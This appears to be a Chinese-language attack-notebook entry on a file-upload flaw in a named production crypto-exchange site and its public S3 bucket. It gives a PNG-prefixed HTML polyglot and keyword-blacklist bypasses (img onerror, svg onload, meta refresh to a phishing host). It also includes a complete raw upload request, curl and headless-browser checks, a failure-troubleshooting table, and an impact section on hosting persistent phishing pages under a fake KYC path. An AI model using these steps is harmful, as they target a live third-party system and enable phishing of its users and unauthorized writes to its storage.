# AEGET 生产 aeget.com /uc/u/file/upload —— 任意扩展名 + category 自由前缀写入 S3（xcoin-1），text/html 公网托管

关联条目（同产品、不同部署/不同结论，先读再动手）：

- `aeget-uc-u-file-upload-s3-content-type-html`（id 495，dev 部署 aeget.linkdevnetwork.com）：扩展名决定 S3 回读 MIME 的原语。
- `aeget-uc-file-upload-img-onerror-img-user-sameorigin-xss-tok`（id 496，dev 部署）：`<img onerror>` 绕黑名单 + `/img/user/*` 同源代理 → 存储型 XSS → 域级 Cookie 窃取。**该条已注明生产 aeget.com 的 `/img/user` 回落 SPA**，本条给出生产侧的完整取证与边界。
- `aeget-otc-commons-upload-img-otc-sameorigin-xss-tok`（id 511）：同产品 OTC 服务零校验上传的对照面。

本条 = **生产 aeget.com**（非 dev），新增两个别的条目没有的事实：

1. 落地桶是 `xcoin-1.s3.ap-northeast-1.amazonaws.com`（换地区、换桶名）；
2. **`category` query 是自由字符串并直接作为对象 key 前缀** → 可指定写入 `kyc/`、`avatar/` 等业务敏感目录；
3. 生产**没有** `/img/*` 同源代理 → 平台域存储型 XSS 不成立，影响限定「受信任云域内容托管 / 品牌钓鱼」。

## 0. 结论速览

| 环节 | 生产 aeget.com 实测结论 |
|---|---|
| 入口 | `POST /uc/u/file/upload?category=<任意>`（网关注册为 `/futures/fapi/user/v1/file/upload`） |
| 认证 | 需有效 JWT；不带 `Authorization` → `403`，响应体 0B（不是匿名面） |
| 内容校验 | 只有一层**字面量 `script` 关键字**黑名单；`<script>` 拒、`<SCRIPT>` 也拒，`<img onerror>`/`<b>`/纯文本全放行 → 不是图片解码 |
| 落地 | `https://xcoin-1.s3.ap-northeast-1.amazonaws.com/<category>/<时间戳+序号>.<最后一段扩展名>` |
| 扩展名 | filename 最后一段决定；`.html`/`.HTML`/`.htm`/`.svg`/无扩展 全部接受 |
| key 前缀 | `category` query 自由字符串，14 个业务档全通（avatar/user/kyc/otc/talk/file/…），直接拼成对象 key |
| 桶策略 | 匿名 GET 可读 |
| 回读 MIME | `.html` → `text/html`；无 `Content-Security-Policy`、无 `X-Content-Type-Options` |
| 同源代理 | `/img/*` 全部回落 7717B SPA index（与随机不存在路径逐字节相同）→ 平台域 XSS 不成立 |
| 影响 | 受信任云域托管任意 HTML/JS 钓鱼落地页；可伪装成「官方 KYC 目录」下的页面；S3 对象长期有效 = 持久水坑 |

## 1. 前置条件

1. 一枚任意有效普通用户 JWT（本产品注册/登录可绕过，见 `aeget-uc-p-register-verifycode-geetest-bypass`；本次用生产账号 80423504 的 token）。
2. 请求头必须齐：`Authorization: <JWT 原值，不加 Bearer>`、`platform: web`、`version: 1.0.0`、`lang: en`、`tenantId: 1`（生产；dev 为 3）、`asi-uuid: <uuid4>`。
3. multipart 字段名固定 `file`。

## 2. payload 构造

前 66 字节必须是合法 1x1 PNG（绕过「不是合法图片魔数」的判定），HTML 直接拼在后面 —— 服务端不解码。

PNG 头（hex，可直接当作字节前缀）：

```
89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489
0000000a49444154789c63000100000500010d0a2db4
0000000049454e44ae426082
```

HTML 侧**规避字面量 `script`**：

```html
<html><body>
<img src=/nope onerror="document.title='X_'+document.domain">
<!-- 或 -->
<svg onload="document.title='X_'+document.domain"></svg>
<!-- 或 -->
<iframe srcdoc="<img src=x onerror=alert(document.domain)>"></iframe>
<!-- 或 -->
<meta http-equiv="refresh" content="0;url=https://<phish-host>/login">
</body></html>
```

## 3. 上传请求（原始报文）

```http
POST /uc/u/file/upload?category=kyc HTTP/1.1
Host: aeget.com
Authorization: <JWT>
platform: web
version: 1.0.0
lang: en
tenantId: 1
asi-uuid: <uuid4>
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="kyc.html"
Content-Type: image/png

<66B 1x1 PNG 魔数><html><body><img src=/nope onerror="document.title='X_'+document.domain"></body></html>
--X--
```

回包：

```json
{"code":0,"msg":"success","data":"https://xcoin-1.s3.ap-northeast-1.amazonaws.com/kyc/2026110123081018064000644.html"}
```

`category` 与 `filename` 的对应关系：

| category | filename | 落地 key |
|---|---|---|
| avatar | poc.html | `avatar/<ts+seq>.html` |
| kyc | kyc.html | `kyc/<ts+seq>.html` |
| user | a.jpg.html | `user/<ts+seq>.html` |
| otc | x.svg | `otc/<ts+seq>.svg` |
| 任意字符串 | 无扩展名 | `<category>/<ts+seq>`（回读 `application/octet-stream`，无浏览器执行价值） |

## 4. 回读与判据（三步，缺一不算「内容托管成立」）

```bash
# 1) 头部：是不是 text/html、有没有缓解头
curl -sI 'https://xcoin-1.s3.ap-northeast-1.amazonaws.com/kyc/<对象名>.html'
# 期望：HTTP/1.1 200；content-type: text/html；无 Content-Security-Policy；无 X-Content-Type-Options

# 2) 字节一致性
curl -s -o out.html 'https://xcoin-1.s3.ap-northeast-1.amazonaws.com/kyc/<对象名>.html'
sha256sum out.html

# 3) 真执行
chromium --headless --disable-gpu --dump-dom 'https://xcoin-1.s3.ap-northeast-1.amazonaws.com/kyc/<对象名>.html' \
  | grep -oE '<title>[^<]*</title>'
# 出现 X_<bucket 域> 之类的标记 = HTML 被当页面渲染并执行
```

注意执行源是 `*.amazonaws.com`：同源策略下**拿不到** aeget.com 的 Cookie / localStorage，所以这里只有钓鱼价值，没有会话窃取价值。

## 5. 校验器边界矩阵（生产实测）

| 正文尾部（前缀均为 66B PNG） | 结果 |
|---|---|
| `<script>alert(1)</script>` | 拒 `{"code":-1,"msg":"不支持的格式"}` |
| `<SCRIPT>alert(1)</SCRIPT>` | 拒（说明黑名单对大小写也命中，不是只匹配小写） |
| `<img src=/nope onerror=...>` | 通过，落地 `.html`，回读 `text/html` |
| 纯文本 / `<b>hi</b>` | 通过 |
| meta refresh | 通过 |

→ 结论：这一层是**字符串黑名单**，不是解码/重编码。若目标后续改成真解码，只剩 PNG `tEXt` / JPEG `COM` / GIF comment 元数据夹带值得再试。

## 6. 扩展名与 Content-Type 判定

- 只看 filename **最后一段**：`a.jpg.html` → `.html`；`x.HTML` → 回读 `text/html`（大写同样生效）；`x.htm`、`x.svg` 均接受；无扩展名也接受但回读 `application/octet-stream`，浏览器会当下载。
- 请求头里的 `Content-Type: image/png` **不影响**落地 MIME，也不决定校验结果。

## 7. 为什么生产没闭环成存储型 XSS（负面知识，别重复试）

```
GET https://aeget.com/img/avatar/687330437775380864.html HTTP/1.1
Host: aeget.com
→ 200，7717B，text/html，正文是 SPA index（sha256=679fde3b…）
```

与随机不存在的路径（如 `/img/avatar/随机id.html`）**逐字节相同** ⇒ 该路径被前端路由兜底，不存在「取 S3 对象同源回显」的静态代理。因此：

- 生产 `aeget.com` 域下没有可执行宿主，`text/html` 对象只会在 `amazonaws.com` 域执行；
- 想升 XSS，先在该部署找任意「按路径可预测地回显 S3 对象」的代理/预览/下载接口（dev 部署的 `/img/user/*` 就是这种，但生产没有），或找其它同源 HTML 回显点；
- 不要拿 dev 的 `/img/user/*` 结论套生产 —— 这条正是踩过的坑。

## 8. 失败原因对照

| 现象 | 原因 | 处置 |
|---|---|---|
| `{"code":-1,"msg":"不支持的格式"}` | 命中字面量 `script`（含大小写变体、`</script>`、`<script src>`），或开头不是合法图片魔数 | 换 `<img onerror>`/`<svg onload>`/`<meta refresh>`；确认前 8 字节 `89504e47 0d0a1a0a` |
| `403` 且响应体 0B | 没带 `Authorization`（接口需有效会话）；网关层直接拒 | 先拿 JWT；`Authorization` 用原值，不加 `Bearer` |
| `405` | 用 GET 打上传接口 | 改 POST multipart |
| 401 / 其它业务码 | `platform`/`version`/`lang`/`tenantId` 缺项、`asi-uuid` 非 uuid4、token 过期 | 按 §3 补全头 |
| 回读 `403 AccessDenied` | 对象名拼错，或该部署桶未开匿名读 | 先用基线 `.png` 探桶策略再谈写入价值 |
| `.html` 落地但浏览器下载 | 回读 `application/octet-stream`、或带 `nosniff` | 看响应头；换 `.html`/`.svg` 或双扩展重传 |
| 平台域打开无脚本执行 | 命中的是 `/img/*` SPA 兜底，不是对象本体 | 按 §7 先确认该部署是否有直通代理 |
| 页面脚本在 amazonaws 源里读不到 Cookie | 跨源 | 属预期；该面只做钓鱼/内容托管，会话窃取要靠同源代理存在 |

## 9. 影响与处置视角

- **可做什么**：在官方云域托管高可信钓鱼页（登录页仿制、KYC 补件页、APK/安装包分发页），并把 URL 伪装成 `.../kyc/...html` 这种业务路径；对象匿名可读、长期有效，等于持久水坑。
- **不可做什么**：不能在该源上执行任意 JS 影响平台用户会话；不能通过 `category` 做路径穿越落到别的桶（category 只是 key 前缀，`../../` 被规范化）。
- **判定该面是否值得上报**：以「官方受信域 + 可控 HTML + 敏感前缀」为准；若同时存在同源回显代理（`/img/*`、预览接口、HTML 附件直出），同一上传原语立刻升级为域级 XSS，按 critical 报。
